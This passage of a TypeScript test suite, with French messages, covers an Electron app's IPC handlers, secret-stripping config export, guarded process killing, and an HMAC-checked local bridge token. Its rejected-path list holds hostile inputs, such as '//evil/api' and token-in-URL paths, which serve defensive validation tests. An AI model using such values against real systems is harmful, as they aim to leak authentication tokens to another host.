      approved = true;
      assert.deepEqual(await h["macro:run"]({}, { steps: [] }), { ok: true });
      assert.equal(ran, 1);
      h["macro:stop"]();
      assert.equal(aborted, 1);
      assert.equal(sent.at(-1), "stop_macro");
    }

    // Drop shelf: list edits, drag of existing files only.
    {
      const { registerShelfIpc } = require("../electron/ipc/shelf-ipc.cjs");
      const { h, ipc } = makeIpc();
      let files = ["/a.txt", "/b.txt"];
      let collapsed = true;
      const opened: boolean[] = [];
      registerShelfIpc(ipc, {
        buildState: () => ({ files }),
        openOrUpdate: (o: { autoShow: boolean }) => (opened.push(o.autoShow), { files }),
        closeWindow: () => {},
        setCollapsed: (c: boolean) => (collapsed = c),
        addPaths: (paths: string[]) => ({ added: paths.length }),
        getFiles: () => files,
        setFiles: (f: string[]) => (files = f),
        isWindowVisible: () => false,
        buildDropSlices: (paths: string[]) => paths.length,
        fileExists: (f: string) => f !== "/gone.txt",
        getDragIcon: () => "icon",
      });
      h["shelf:open"]();
      assert.equal(collapsed, false);
      assert.deepEqual(h["shelf:removeFile"]({}, "/a.txt"), { files: ["/b.txt"] });
      assert.deepEqual(opened, [true, false], "Retrait : la fenêtre cachée reste cachée");
      assert.deepEqual(h["shelf:addFiles"]({}, "pas une liste"), { added: 0 });
      assert.equal(h["drop:getSlices"]({}, null), 0);
      let dragged: any = null;
      h["shelf:startDrag"]({ sender: { startDrag: (d: unknown) => (dragged = d) } }, ["/gone.txt", " /b.txt "]);
      assert.deepEqual(dragged, { file: "/b.txt", files: ["/b.txt"], icon: "icon" }, "Glisser : fichiers existants seulement");
      dragged = null;
      h["shelf:startDrag"]({ sender: { startDrag: (d: unknown) => (dragged = d) } }, "/gone.txt");
      assert.equal(dragged, null);
      h["shelf:clear"]();
      assert.deepEqual(files, []);
    }
    // Wheel configuration and single profiles (D.8).
    {
      const cfgIpc = require("../electron/ipc/config-ipc.cjs");
      const configGuard = require("../electron/config-guard.cjs");
      const secret = "sk-ant-api03-" + "x".repeat(40);
      assert.equal(configGuard.containsSecretText({ text: secret }), true, "Précondition : la clé d'essai est vue comme un secret");

      // Shareable export: device-only settings and items with a secret are removed.
      const config = {
        version: "2.5.9",
        settings: { theme: "dark", launchAtStartup: true, bugReportWebhookUrl: "https://hook", excludedExes: ["a.exe"], tapAction: { type: "text", text: secret } },
        profiles: [{ id: "p1", name: "Ok" }, { id: "p2", name: "Clé", ring1: [{ text: secret }] }],
        macros: [{ id: "m1", steps: [] }],
        scratchpad: "notes privées",
      };
      const { payload, removed } = cfgIpc.buildShareableExport(config, configGuard);
      assert.equal(removed, 1);
      assert.deepEqual(payload.profiles.map((p: any) => p.id), ["p1"]);
      assert.deepEqual(Object.keys(payload).sort(), ["macros", "profiles", "settings", "version"], "Ni bloc-notes ni extraits dans l'export à partager");
      for (const k of cfgIpc.DEVICE_ONLY_SETTINGS) assert.ok(!(k in payload.settings), "Réglage propre à l'appareil retiré : " + k);
      assert.ok(!("tapAction" in payload.settings), "Action du tap avec un secret retirée");
      assert.equal(payload.settings.theme, "dark");
      assert.equal(config.settings.launchAtStartup, true, "La configuration en mémoire n'est pas modifiée");
      assert.equal(cfgIpc.normalizeConfigExportPath("C:/a/conf"), "C:/a/conf.kaonawheel.json");
      assert.equal(cfgIpc.normalizeConfigExportPath("C:/a/conf.json"), "C:/a/conf.json");
      assert.equal(cfgIpc.profileFileSlug({ name: "  Mon Profil Été! " }), "mon-profil-t");
      assert.equal(cfgIpc.profileFileSlug({ name: "***" }), "profile");

      // Imported profile: envelope or bare, "global" id never kept, invalid rejected.
      const fr = (f: string) => f;
      const fromEnvelope = cfgIpc.buildImportedProfile({ schema: "kaona-wheel-profile-v1", profile: { id: "global", name: "x".repeat(80), ring1: [] } }, { configGuard, msgLocale: fr, now: () => 42 });
      assert.equal(fromEnvelope.id, "prof_42", "L'id global n'est jamais repris");
      assert.equal(fromEnvelope.name.length, 60);
      assert.equal(fromEnvelope.isDefault, false);
      assert.equal(cfgIpc.buildImportedProfile({ id: "p9", ring1: [] }, { configGuard, msgLocale: fr }).id, "p9");
      assert.equal(cfgIpc.buildImportedProfile({ nope: true }, { configGuard, msgLocale: fr }), null);
      assert.equal(cfgIpc.buildImportedProfile(null, { configGuard, msgLocale: fr }), null);

      // Handlers, with fake dialogs and approvals.
      const makeCfg = (opts: { untrusted?: any[]; choice?: string; confirm?: number; saveTo?: string; openFile?: any; kind?: number }) => {
        const { h, ipc } = makeIpc();
        let current: any = { version: "2.5.9", settings: { theme: "dark", launchAtStartup: true }, profiles: [{ id: "def", isDefault: true, name: "Défaut", ring1: [] }], macros: [], deletedProfileIds: ["p9"] };
        const log: string[] = [];
        const written: Record<string, string> = {};
        cfgIpc.registerConfigIpc(ipc, {
          getConfig: () => current,
          setConfig: (c: any) => (current = c),
          applyConfig: () => log.push("apply"),
          buildBootstrap: () => ({ config: current, platform: "test" }),
          deepMergeConfig: (c: any) => ({ ...c, merged: true }),
          defaultConfig: { version: "2.5.9", settings: {}, profiles: [], macros: [] },
          configGuard,
          approvals: {
            listUntrustedSensitive: () => opts.untrusted || [],
            getLocallyTrustedFingerprints: () => new Set(),
            confirmImportOfSensitive: async () => (log.push("confirmSensitive"), opts.choice || "cancel"),
            quarantineSensitive: () => log.push("quarantine"),
            releaseSensitive: () => log.push("release"),
          },
          dialog: {
            showMessageBox: async () => (log.push("box"), { response: opts.kind ?? opts.confirm ?? 1 }),
            showSaveDialog: async () => (opts.saveTo ? { canceled: false, filePath: opts.saveTo } : { canceled: true }),
            showOpenDialog: async () => (opts.openFile ? { canceled: false, filePaths: ["in.json"] } : { canceled: true }),
          },
          getParentWindow: () => null,
          getDocumentsDir: () => "/docs",
          readImportedJsonFile: () => opts.openFile,
          writeTextFile: (f: string, t: string) => (written[f] = t),
          msgLocale: fr,
          path,
          now: () => Date.parse("2026-11-26T12:00:00Z"),
        });
        return { h, log, written, cur: () => current };
      };

      {
        const t = makeCfg({});
        assert.deepEqual(t.h["wheel:getBootstrap"]().platform, "test");
        const saved = t.h["wheel:saveConfig"]({}, { settings: { theme: "light" }, profiles: [] });
        assert.equal(saved.merged, true);
        assert.deepEqual(t.log, ["apply"]);
        const reset = t.h["wheel:resetDefaults"]();
        assert.deepEqual(reset.profiles, []);
        reset.profiles.push("x");
        assert.deepEqual(t.h["wheel:resetDefaults"]().profiles, [], "Réinitialisation : copie neuve des valeurs par défaut");
      }
      {
        const t = makeCfg({ kind: 0 });
        assert.deepEqual(await t.h["wheel:exportConfig"](), { ok: false }, "Export annulé");
        const t2 = makeCfg({ kind: 1, saveTo: "/out/conf" });
        const r = await t2.h["wheel:exportConfig"]();
        assert.deepEqual(r, { ok: true, filePath: "/out/conf.kaonawheel.json", shareable: true, removed: 0 });
        assert.ok(!("launchAtStartup" in JSON.parse(t2.written["/out/conf.kaonawheel.json"]).settings));
        const t3 = makeCfg({ kind: 2, saveTo: "/out/full.json" });
        await t3.h["wheel:exportConfig"]();
        assert.equal(JSON.parse(t3.written["/out/full.json"]).settings.launchAtStartup, true, "Sauvegarde complète : tout");
      }
      {
        // Whole-config import: invalid file, user cancels, sensitive items quarantined.
        const bad = makeCfg({ openFile: "pas un objet" });
        assert.equal((await bad.h["wheel:importConfig"]()).ok, false);
        assert.deepEqual(bad.log, []);
        const good = { version: "2.5.9", settings: {}, profiles: [{ id: "p1", name: "A", ring1: [] }], macros: [] };
        const cancel = makeCfg({ openFile: good, confirm: 0 });
        assert.deepEqual(await cancel.h["wheel:importConfig"](), { ok: false });
        assert.deepEqual(cancel.log, ["box"], "Pas d'import sans confirmation");
        const q = makeCfg({ openFile: good, untrusted: [{ fp: "x" }], choice: "ask" });
        const r = await q.h["wheel:importConfig"]();
        assert.equal(r.ok, true);
        assert.deepEqual(q.log, ["confirmSensitive", "quarantine", "apply"], "Actions sensibles venues d'ailleurs : quarantaine, pas de seconde boîte");
        const c2 = makeCfg({ openFile: good, untrusted: [{ fp: "x" }], choice: "cancel" });
        assert.deepEqual(await c2.h["wheel:importConfig"](), { ok: false });
        assert.ok(!c2.log.includes("apply"));
      }
      {
        // Single profile: export envelope, import adds it and revives a deleted id, never replaces a default.
        const t = makeCfg({ saveTo: "/out/p" });
        assert.equal((await t.h["profile:exportSingle"]({}, "nope")).ok, false);
        const ex = await t.h["profile:exportSingle"]({}, "def");
        assert.equal(ex.filePath, "/out/p.kaonaprofile.json");
        const env = JSON.parse(t.written[ex.filePath]);
        assert.equal(env.schema, "kaona-wheel-profile-v1");
        assert.equal(env.exportedAt, "2026-11-26T12:00:00.000Z");
        const imp = makeCfg({ openFile: { profile: { id: "p9", name: "Neuf", ring1: [] } } });
        const r = await imp.h["profile:importSingle"]();
        assert.equal(r.ok, true);
        assert.deepEqual(imp.cur().profiles.map((p: any) => p.id), ["def", "p9"]);
        assert.deepEqual(imp.cur().deletedProfileIds, [], "Profil importé retiré de la liste des supprimés");
        const def = makeCfg({ openFile: { profile: { id: "def", name: "Remplaçant", ring1: [] } } });
        await def.h["profile:importSingle"]();
        assert.equal(def.cur().profiles[0].name, "Défaut", "Un profil par défaut n'est jamais écrasé par un import");
        assert.equal(def.cur().profiles.length, 2);
        const sens = makeCfg({ openFile: { profile: { id: "p7", ring1: [] } }, untrusted: [{ fp: "y" }], choice: "cancel" });
        assert.deepEqual(await sens.h["profile:importSingle"](), { ok: false });
        assert.equal(sens.cur().profiles.length, 1);
        const invalid = makeCfg({ openFile: { foo: 1 } });
        assert.equal((await invalid.h["profile:importSingle"]()).ok, false);
      }
    }

    // « Tuer un processus » : process.kill, jamais taskkill (le source ne lance plus taskkill.exe).
    {
      const { killProcess } = require("../electron/kill-process.cjs");
      const sent: number[] = [];
      await killProcess("500", { kill: (pid: number) => sent.push(pid) });
      assert.deepEqual(sent, [500], "Le PID est tué directement, sans processus externe");
      await assert.rejects(() => killProcess(4, { kill: () => sent.push(4) }), /PID invalide/);
      await assert.rejects(() => killProcess("abc", { kill: () => sent.push(-1) }), /PID invalide/);
      await assert.rejects(() => killProcess(501, { kill: () => { throw Object.assign(new Error("ESRCH"), { code: "ESRCH" }); } }), /ESRCH/, "Une erreur du système remonte à l'appelant");
      assert.deepEqual(sent, [500]);
      const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
      assert.ok(!/taskkill/i.test(mainSrc), "electron/main.cjs ne lance plus taskkill");
      // Arrêt demandé par l'installeur : l'overlay (closable:false) ne doit pas empêcher app.quit() d'aboutir.
      assert.match(mainSrc, /app\.on\("before-quit"[\s\S]*?destroyUnclosableWindows\(\)/, "before-quit détruit les fenêtres non fermables (overlay)");
      assert.match(fs.readFileSync(path.join(root, "electron", "window-options.cjs"), "utf8"), /closable: false/, "L'overlay reste non fermable : le correctif de before-quit est donc nécessaire");
      assert.match(fs.readFileSync(path.join(root, "scripts", "build-windows-installer.mjs"), "utf8"), /writeFileSync\(nsiScriptPath, "\ufeff" \+ nsiContent/, "Le script NSIS est écrit avec un BOM UTF-8 (accents des boîtes de l'installeur)");
      logPass("Action « tuer un processus » : process.kill(pid), plus de taskkill dans main.cjs");
    }

    // System tools (D.8): only listed, still-listening PIDs may be killed.
    {
      const { refusePortKill, registerSystemIpc } = require("../electron/ipc/system-ipc.cjs");
      const fr = (f: string) => f;
      assert.equal(refusePortKill(4, { ownPid: 100, listedPids: new Set([4]), msgLocale: fr }), "PID protégé");
      assert.equal(refusePortKill(100, { ownPid: 100, listedPids: new Set([100]), msgLocale: fr }), "PID protégé");
      assert.equal(refusePortKill(1.5, { ownPid: 100, listedPids: new Set(), msgLocale: fr }), "PID protégé");
      assert.match(refusePortKill(500, { ownPid: 100, listedPids: new Set(), msgLocale: fr }), /absent/);
      assert.equal(refusePortKill(500, { ownPid: 100, listedPids: new Set([500]), msgLocale: fr }), null);
      assert.match(refusePortKill(500, { ownPid: 100, listedPids: new Set([500]), freshPorts: [{ pid: 600 }], msgLocale: fr }), /n'écoute plus/);

      const makeSys = (platform: string, over: Record<string, any> = {}) => {
        const { h, ipc } = makeIpc();
        const log: string[] = [];
        let ports = [{ pid: 500 }, { pid: 501 }];
        let launch = false;
        registerSystemIpc(ipc, {
          platform,
          ownPid: 100,
          setLaunchAtStartup: (v: boolean) => (launch = v),
          getLaunchAtStartup: () => launch,
          performCleanRelaunch: () => log.push("relaunch"),
          isAdmin: () => false,
          relaunchElevated: async () => log.push("uac"),
          exitForElevatedRelaunch: () => log.push("exit"),
          getAppDir: () => "/app",
          getDataDir: () => "/data",
          openPath: async (d: string) => log.push("open:" + d),
          toggleKeepAwake: (x?: boolean) => !!x,
          listLocalPorts: async () => ({ ports }),
          killProcess: async (pid: number) => log.push("kill:" + pid),
          flushDns: async () => log.push("dns"),
          queryPermissions: () => ({ ok: true }),
          requestMacPermission: async (k: string) => log.push("perm:" + k),
          isDaemonReady: () => false,
          startDaemon: async () => log.push("daemon"),
          msgLocale: fr,
          ...over,
        });
        return { h, log, setPorts: (p: any[]) => (ports = p) };
      };
      {
        const t = makeSys("win32");
        assert.equal(t.h["system:setLaunchAtLogin"]({}, "oui"), true);
        assert.deepEqual(await t.h["system:killPortProcess"]({}, 500), { ok: false, error: "Processus absent de la liste des ports." }, "Rien avant d'avoir listé les ports");
        await t.h["system:listLocalPorts"]();
        assert.deepEqual(await t.h["system:killPortProcess"]({}, "500"), { ok: true });
        t.setPorts([{ pid: 500 }]);
        assert.equal((await t.h["system:killPortProcess"]({}, 501)).ok, false, "Processus qui n'écoute plus : pas tué");
        assert.equal((await t.h["system:killPortProcess"]({}, 999)).ok, false);
        assert.deepEqual(t.log.filter((l) => l.startsWith("kill:")), ["kill:500"]);
        t.h["system:openFolder"]({}, "appPath");
        t.h["system:openFolder"]({}, "C:/Windows");
        await new Promise((r) => setImmediate(r));
        assert.deepEqual(t.log.filter((l) => l.startsWith("open:")), ["open:/app", "open:/data"], "Seuls le dossier de l'app et celui des données s'ouvrent");
        assert.deepEqual(t.h["system:toggleKeepAwake"]({}, true), { ok: true, keepAwake: true });
        assert.deepEqual(await t.h["system:flushDns"](), { ok: true });
        assert.deepEqual(await t.h["system:relaunchAdmin"](), { ok: true });
        assert.deepEqual(t.log.slice(-2), ["uac", "exit"]);
        await t.h["system:requestPermission"]({}, "screen");
        assert.equal(t.log.at(-1), "daemon", "Windows : démarrage du daemon s'il est arrêté");
      }
      {
        const refused = makeSys("win32", { relaunchElevated: async () => { throw new Error("UAC refusé"); } });
        assert.deepEqual(await refused.h["system:relaunchAdmin"](), { ok: false, canceled: true, error: "UAC refusé" });
        assert.ok(!refused.log.includes("exit"), "UAC refusé : l'app reste ouverte");
        const admin = makeSys("win32", { isAdmin: () => true });
        assert.deepEqual(await admin.h["system:relaunchAdmin"](), { ok: true, alreadyAdmin: true });
        const perUser = makeSys("win32", { elevatedRelaunchRefusal: async () => "Installé dans AppData" });
        assert.deepEqual(await perUser.h["system:relaunchAdmin"](), { ok: false, blocked: true, error: "Installé dans AppData" });
        assert.ok(!perUser.log.includes("uac") && !perUser.log.includes("exit"), "Installation par utilisateur : aucune demande UAC");
        const probeFails = makeSys("win32", { elevatedRelaunchRefusal: async () => { throw new Error("reg"); } });
        assert.equal((await probeFails.h["system:relaunchAdmin"]()).blocked, true, "Dossier inconnu : pas de demande UAC");
        assert.ok(!probeFails.log.includes("uac"));
        const machine = makeSys("win32", { elevatedRelaunchRefusal: async () => null });
        assert.deepEqual(await machine.h["system:relaunchAdmin"](), { ok: true }, "Program Files : relance permise");
        const mac = makeSys("darwin");
        assert.deepEqual(await mac.h["system:relaunchAdmin"](), { ok: false, error: "Windows only" });
        await mac.h["system:requestPermission"]({}, "anything");
        assert.equal(mac.log.at(-1), "perm:accessibility");
        const dnsFail = makeSys("linux", { flushDns: async () => { throw new Error("pas de resolvectl"); } });
        assert.deepEqual(await dnsFail.h["system:flushDns"](), { ok: false, error: "pas de resolvectl" });
      }
    }
    const mainIpcSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    for (const prefix of ['ipcMain.handle("system:set', 'ipcMain.handle("system:restart', 'ipcMain.handle("system:relaunch', 'ipcMain.handle("system:open', 'ipcMain.handle("system:toggle', 'ipcMain.handle("system:list', 'ipcMain.handle("system:kill', 'ipcMain.handle("system:flush', 'ipcMain.handle("system:check', 'ipcMain.handle("system:request', 'ipcMain.handle("profile:', 'ipcMain.handle("wheel:getBootstrap', 'ipcMain.handle("wheel:saveConfig', 'ipcMain.handle("wheel:resetDefaults', 'ipcMain.handle("wheel:exportConfig', 'ipcMain.handle("wheel:importConfig', 'ipcMain.handle("win:','ipcMain.on("audio:', 'ipcMain.handle("audio:', 'ipcMain.handle("clipboard:', 'ipcMain.handle("kaonaAccount:', 'ipcMain.handle("macro:', 'ipcMain.handle("trigger:', 'ipcMain.handle("shelf:', 'ipcMain.on("shelf:', 'ipcMain.handle("drop:']) {
      assert.ok(!mainIpcSrc.includes(prefix), "Plus de copie dans main.cjs : " + prefix);
    }
    logPass("IPC par domaine (electron/ipc/ : fenêtre, audio, presse-papiers, compte Kaona, macros, étagère, configuration et profils, système) : valeurs bornées, macros non approuvées bloquées, imports contrôlés, seuls les PID listés tués");
  }

  // 4k. Kaona Capture bridge with its token (electron/capture-bridge.cjs)
  {
    const cb = require("../electron/capture-bridge.cjs");
    const http = await import("node:http");
    // Shared folder: same rule as Kaona Capture.
    assert.equal(cb.resolveKaonaSharedRoot("win32", { APPDATA: "C:\\R" }, "C:\\U"), "C:\\R");
    assert.equal(cb.resolveKaonaSharedRoot("darwin", {}, "/Users/l"), path.join("/Users/l", "Library", "Application Support"));
    assert.equal(cb.resolveKaonaSharedRoot("linux", { XDG_DATA_HOME: "/x" }, "/home/l"), "/x");
    assert.equal(cb.resolveKaonaSharedRoot("linux", {}, "/home/l"), path.join("/home/l", ".local", "share"));
    const tokA = "a".repeat(64);
    const tokB = "b".repeat(64);
    assert.deepEqual(cb.parseBridgeInfo(JSON.stringify({ port: 1234, token: tokA })), { port: 1234, token: tokA });
    assert.equal(cb.parseBridgeInfo(JSON.stringify({ port: 1, token: "court" })), null, "Jeton mal formé refusé");
    assert.equal(cb.parseBridgeInfo("pas du json"), null);

    // Proof that the server knows the token, without receiving it.
    const crypto = await import("node:crypto");
    const challengeX = "ab".repeat(32);
    assert.equal(
      cb.computeBridgeProof(tokA, challengeX),
      crypto.createHmac("sha256", tokA).update("kaona-capture-bridge/v1:" + challengeX).digest("hex"),
      "Preuve : HMAC-SHA256(jeton, \"kaona-capture-bridge/v1:\" + défi)"
    );
    assert.equal(cb.bridgeProofMatches(cb.computeBridgeProof(tokA, challengeX), tokA, challengeX), true);
    assert.equal(cb.bridgeProofMatches(cb.computeBridgeProof(tokA, challengeX).toUpperCase(), tokA, challengeX), true);
    assert.equal(cb.bridgeProofMatches(cb.computeBridgeProof(tokB, challengeX), tokA, challengeX), false, "Preuve d'un autre jeton refusée");
    assert.equal(cb.bridgeProofMatches(cb.computeBridgeProof(tokA, "cd".repeat(32)), tokA, challengeX), false, "Preuve d'un autre défi refusée");
    assert.equal(cb.bridgeProofMatches("", tokA, challengeX), false);
    assert.equal(cb.bridgeProofMatches(undefined, tokA, challengeX), false);

    // A local server that behaves like Capture: proves it knows `proofKey` on
    // GET /api/health, and answers 401 without the right X-Kaona-Token.
    let expected = tokA;
    let proofKey: string | null = tokA;
    let connections = 0;
    const seen: string[] = [];
    const healthTokens: string[] = [];
    // which connection carried each request, and health answers that close it.
    const reqLog: { url: string; sock: number }[] = [];
    let closeAfterHealth = 0;
    const srv = http.createServer((req, res) => {
      const challenge = String(req.headers["x-kaona-challenge"] || "");
      reqLog.push({ url: String(req.url), sock: (req.socket as any).__kwId });
      if (req.url === "/api/health") {
        healthTokens.push(String(req.headers["x-kaona-token"] || ""));
        const headers: Record<string, string> = { "Content-Type": "application/json" };
        if (closeAfterHealth > 0) {
          closeAfterHealth--;
          headers.Connection = "close";
        }
        if (proofKey && /^[a-f0-9]{64}$/.test(challenge)) headers["X-Kaona-Proof"] = cb.computeBridgeProof(proofKey, challenge);
        res.writeHead(200, headers);
        res.end(JSON.stringify({ ok: true }));
        return;
      }
      seen.push(String(req.headers["x-kaona-token"] || ""));
      const okTok = req.headers["x-kaona-token"] === expected;
      res.writeHead(okTok ? 200 : 401, { "Content-Type": "application/json" });
      res.end(JSON.stringify(okTok ? { ok: true, path: req.url } : { ok: false, error: "Token required" }));
    });
    srv.on("connection", (sock) => {
      connections++;
      (sock as any).__kwId = connections;
    });
    await new Promise<void>((r) => srv.listen(0, "127.0.0.1", () => r()));
    const port = (srv.address() as any).port;
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "kw-capture-"));
    try {
      const infoPath = path.join(tmpDir, "Kaona Shared", "capture-bridge.json");
      // No capture-bridge.json: nothing is sent at all, not even to the default or overridden port.
      const noFile = cb.createCaptureBridgeClient({ infoPath, portOverride: port });
      assert.equal(await noFile.request("GET", "/api/library", null, 500), null);
      assert.equal(connections, 0, "Sans capture-bridge.json, aucune connexion");

      const client = cb.createCaptureBridgeClient({ infoPath });
      fs.mkdirSync(path.dirname(infoPath), { recursive: true });
      fs.writeFileSync(infoPath, JSON.stringify({ app: "kaona-capture", port, token: tokA }));
      assert.deepEqual(await client.request("POST", "/api/capture", { mode: "photo" }, 2000), { ok: true, path: "/api/capture" }, "Preuve vérifiée, puis jeton envoyé, port lu dans le fichier");
      assert.deepEqual(healthTokens, [""], "Le défi part sans le jeton");
      // Capture restarted with a new token: file reread before the call, proof checked with the new token.
      expected = tokB;
      proofKey = tokB;
      fs.writeFileSync(infoPath, JSON.stringify({ app: "kaona-capture", port, token: tokB }));
      const t = new Date(Date.now() + 5000);
      fs.utimesSync(infoPath, t, t);
      seen.length = 0;
      assert.deepEqual(await client.request("GET", "/api/library?limit=6", null, 2000), { ok: true, path: "/api/library?limit=6" });
      assert.deepEqual(seen, [tokB], "Fichier modifié : relu avant l'appel");
      // Proof valid but the route refuses the token: clean refusal.
      expected = "c".repeat(64);
      assert.deepEqual(await client.request("GET", "/api/library", null, 2000), { ok: false, error: "capture_bridge_unauthorized" });

      // Something else on the port (no proof, or a wrong one): treated as absent, the token never leaves.
      for (const impostorKey of [null, "c".repeat(64)]) {
        proofKey = impostorKey;
        seen.length = 0;
        assert.equal(await client.request("GET", "/api/library?limit=6", null, 2000), null, "Serveur qui ne prouve pas connaître le jeton : ignoré");
        assert.deepEqual(seen, [], "Aucune requête avec jeton vers un serveur non authentifié");
      }
      assert.ok(healthTokens.every((tok) => tok === ""), "Le jeton n'est jamais joint au défi");

      // ── preuve et jeton sur la même connexion ──
      proofKey = tokB;
      expected = tokB;
      reqLog.length = 0;
      assert.deepEqual(await client.request("GET", "/api/library?limit=6", null, 2000), { ok: true, path: "/api/library?limit=6" });
      assert.equal(reqLog.length, 2, "une preuve puis une requête");
      assert.equal(reqLog[0].url, "/api/health");
      assert.equal(reqLog[1].sock, reqLog[0].sock, "le jeton part sur la connexion qui a prouvé connaître le jeton");
      // The proven connection closes before the request: no token on a new connection, the proof is asked again there.
      closeAfterHealth = 1;
      reqLog.length = 0;
      seen.length = 0;
      assert.deepEqual(await client.request("POST", "/api/capture", { mode: "photo" }, 2000), { ok: true, path: "/api/capture" });
      assert.deepEqual(reqLog.map((r) => r.url), ["/api/health", "/api/health", "/api/capture"], "connexion fermée après la preuve = nouvelle preuve");
      assert.notEqual(reqLog[1].sock, reqLog[0].sock);
      assert.equal(reqLog[2].sock, reqLog[1].sock, "jeton sur la connexion de la seconde preuve");
      assert.deepEqual(seen, [tokB]);
      // Always closed after the proof: the token never leaves, Capture is treated as absent.
      closeAfterHealth = 99;
      reqLog.length = 0;
      seen.length = 0;
      assert.equal(await client.request("GET", "/api/library", null, 2000), null, "jamais de jeton sur une connexion non prouvée");
      assert.deepEqual(seen, [], "aucune requête avec jeton");
      assert.deepEqual(reqLog.map((r) => r.url), ["/api/health", "/api/health"], "deux preuves au plus, puis abandon");
      closeAfterHealth = 0;
      {
        const agent = cb.createSingleConnectionAgent(http);
        assert.equal(agent.maxSockets, 1, "un seul socket par échange");
        assert.equal(agent.keepAlive, true);
        agent.destroy();
      }

      // ── le jeton ne part jamais dans une URL ──
      assert.equal(cb.isSafeBridgePath("/api/capture", tokB), true);
      assert.equal(cb.isSafeBridgePath("/api/library?limit=6", tokB), true);
      for (const bad of ["/api/x?token=" + tokB, "/api/x?Token=1", "/api/x?access_token=1", "/api/" + tokB, "http://127.0.0.1/api/x", "//evil/api", "/api/../x", "/autre", "", "/api/x#token"]) {
        assert.equal(cb.isSafeBridgePath(bad, tokB), false, `chemin refusé (${bad.slice(0, 24)})`);
      }
      const before = connections;
      seen.length = 0;
      assert.deepEqual(await client.request("GET", "/api/library?token=" + tokB, null, 2000), { ok: false, error: "capture_bridge_bad_path" });
      assert.equal(connections, before, "chemin refusé avant toute connexion");
      assert.deepEqual(seen, []);
      const bridgeSrc = fs.readFileSync(path.join(root, "electron", "capture-bridge.cjs"), "utf8");
      assert.ok(!/[?&]token=/.test(bridgeSrc.replace(/^\s*\/\/.*$/gm, "")), "aucun ?token= construit par Wheel");

      // ── nouveau jeton à chaque démarrage de Capture, même date de fichier ──
      const stBefore = fs.statSync(infoPath);
      for (const rotated of ["d".repeat(64), "e".repeat(64), "f".repeat(64)]) {
        expected = rotated;
        proofKey = rotated;
        fs.writeFileSync(infoPath, JSON.stringify({ app: "kaona-capture", port, token: rotated }));
        fs.utimesSync(infoPath, stBefore.atime, stBefore.mtime);
        seen.length = 0;
        assert.deepEqual(await client.request("GET", "/api/library?limit=6", null, 2000), { ok: true, path: "/api/library?limit=6" }, "jeton renouvelé repris");
        assert.deepEqual(seen, [rotated], "seul le nouveau jeton part, après une preuve faite avec lui");
      }

      // Capture not running: null, so the caller falls back to launching it.
      srv.close();
      assert.equal(await client.request("GET", "/api/library", null, 500), null);
    } finally {
      srv.close();
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
    const engineSrc = fs.readFileSync(path.join(root, "electron", "integrations-engine.cjs"), "utf8");
    assert.ok(engineSrc.includes("captureBridge.request(") && !engineSrc.includes("http.request("), "Tous les appels au pont Capture passent par capture-bridge.cjs");
    logPass("Pont Kaona Capture (electron/capture-bridge.cjs) : preuve HMAC du serveur avant tout envoi du jeton, rien sans capture-bridge.json, jeton X-Kaona-Token, port du fichier, relecture après redémarrage de Capture");
    logPass("Pont Kaona Capture : preuve et jeton sur une seule connexion, jamais de jeton dans l'URL, jeton renouvelé à chaque démarrage repris même à date égale");
  }

  // 4l bis. Publication through the kaona-api admin port (scripts/publish-*.mjs)
  {
    const pe = await import("./publish-endpoint.mjs");
    const pr = await import("./publish-release.mjs");
    const ADMIN = "https://admin.example.com:8443";
    const PUB = "https://api.example.com";
    const PUBENV = { KAONA_API_URL: PUB };
    assert.deepEqual(pe.resolvePublishTarget(PUBENV), { base: PUB, via: "public", readBase: PUB }, "Sans KAONA_API_ADMIN_URL : adresse publique");
    assert.throws(() => pe.resolvePublishTarget({}), /KAONA_API_URL/, "Aucune adresse par défaut");
    assert.equal(pe.resolvePublishTarget({ ...PUBENV, KAONA_API_ADMIN_URL: "  " }).via, "public", "Vide = non défini");
    assert.equal(pe.resolvePublishTarget({ KAONA_API_URL: "https://api.example.net/" }).base, "https://api.example.net");
    const adminTarget = pe.resolvePublishTarget({ KAONA_API_ADMIN_URL: `${ADMIN}/`, KAONA_API_URL: "https://api.example.net" });
    assert.deepEqual(adminTarget, { base: ADMIN, via: "admin", readBase: "https://api.example.net" }, "Le port admin prend toutes les publications");
    for (const bad of ["pas une url", "http://admin.example.com:8443", "https://u:p@admin.example.com:8443", `${ADMIN}/v1`, `${ADMIN}?x=1`, `${ADMIN}#a`, "ftp://admin.example.com:8443"]) {
      assert.throws(() => pe.resolvePublishTarget({ ...PUBENV, KAONA_API_ADMIN_URL: bad }), /KAONA_API_ADMIN_URL/, "Adresse admin douteuse : arrêt, jamais de repli (" + bad + ")");
    }
    assert.equal(pe.parseAdminUrl("http://127.0.0.1:8443"), "http://127.0.0.1:8443", "http seulement vers la boucle locale");
    assert.throws(() => pe.parseAdminUrl("http://10.0.0.2:8443"));
    const file = { readFile: (f: string) => (f === "/x/token.txt" ? "partage\n" : "") };
    assert.deepEqual(pe.resolveUpdatesToken({ KAONA_UPDATES_TOKEN_WHEEL: " wheel ", KAONA_UPDATES_TOKEN: "autre", UPDATES_TOKEN: "tout" }, file), { token: "wheel", source: "KAONA_UPDATES_TOKEN_WHEEL" }, "Jeton propre à Wheel d'abord");
    assert.deepEqual(pe.resolveUpdatesToken({ KAONA_UPDATES_TOKEN_WHEEL: "  ", KAONA_UPDATES_TOKEN: "appli", UPDATES_TOKEN: "tout" }, file), { token: "appli", source: "KAONA_UPDATES_TOKEN" }, "Vide = non défini, ancien nom ensuite");
    assert.deepEqual(pe.resolveUpdatesToken({ KAONA_UPDATES_TOKEN_WHEEL_FILE: "/x/token.txt", UPDATES_TOKEN: "tout" }, file), { token: "partage", source: "KAONA_UPDATES_TOKEN_WHEEL_FILE" }, "Forme _FILE du jeton propre à Wheel");
    assert.throws(() => pe.resolveUpdatesToken({ KAONA_UPDATES_TOKEN_WHEEL_FILE: "/x/absent.txt", UPDATES_TOKEN: "tout" }, file), /KAONA_UPDATES_TOKEN_WHEEL_FILE/, "_FILE illisible : arrêt, pas de repli");
    assert.deepEqual(pe.resolveUpdatesToken({}, file), { token: "", source: "" }, "Aucun emplacement par défaut");
    assert.ok(!/homedir|\.tauri/.test(fs.readFileSync(path.join(root, "scripts", "publish-endpoint.mjs"), "utf8")), "Aucun fichier de jeton lu dans le dossier personnel");
